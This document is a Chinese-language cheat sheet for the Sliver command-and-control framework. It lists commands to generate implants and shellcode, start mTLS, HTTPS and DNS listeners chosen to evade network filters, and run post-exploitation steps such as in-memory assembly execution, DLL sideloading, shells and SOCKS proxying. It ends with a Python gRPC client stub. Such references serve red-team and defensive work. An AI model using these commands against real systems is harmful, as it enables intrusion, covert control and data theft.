# API 参考：Sliver C2 框架

## Sliver CLI 命令
| 命令 | 描述 |
|---------|-------------|
| `generate --mtls host:port` | 生成会话植入物 |
| `generate beacon --mtls host:port` | 生成信标植入物 |
| `mtls --lhost IP --lport PORT` | 启动 mTLS 监听器 |
| `https --lhost IP --lport PORT` | 启动 HTTPS 监听器 |
| `dns --domains domain.com` | 启动 DNS 监听器 |
| `sessions` | 列出活跃会话 |
| `beacons` | 列出活跃信标 |
| `use SESSION_ID` | 与会话交互 |

## 生成选项
| 标志 | 描述 |
|------|-------------|
| `--name` | 植入物名称 |
| `--os` | 目标操作系统（windows/linux/darwin） |
| `--arch` | 架构（amd64/386/arm64） |
| `--format` | exe/shellcode/shared-lib |
| `--seconds` | 信标回调间隔 |
| `--jitter` | 信标抖动百分比 |
| `--mtls` | mTLS C2 端点 |
| `--https` | HTTPS C2 端点 |
| `--dns` | DNS C2 域名 |

## 监听器类型
| 类型 | 端口 | 使用场景 |
|------|------|----------|
| mTLS | 8888 | 加密、可靠 |
| HTTPS | 443 | 混入 Web 流量 |
| DNS | 53 | 绕过网络过滤器 |
| WireGuard | 51820 | 基于 VPN 的 C2 |

## 后渗透
```
execute-assembly     # 在内存中执行 .NET 程序集
sideload             # DLL 侧加载
shell                # 交互式 shell
upload/download      # 文件传输
portfwd              # 端口转发
socks5               # SOCKS5 代理
```

## Sliver gRPC API（Protobuf）
```python
import grpc
from sliverpb import client_pb2_grpc
channel = grpc.secure_channel("localhost:31337", credentials)
stub = client_pb2_grpc.SliverRPCStub(channel)
```
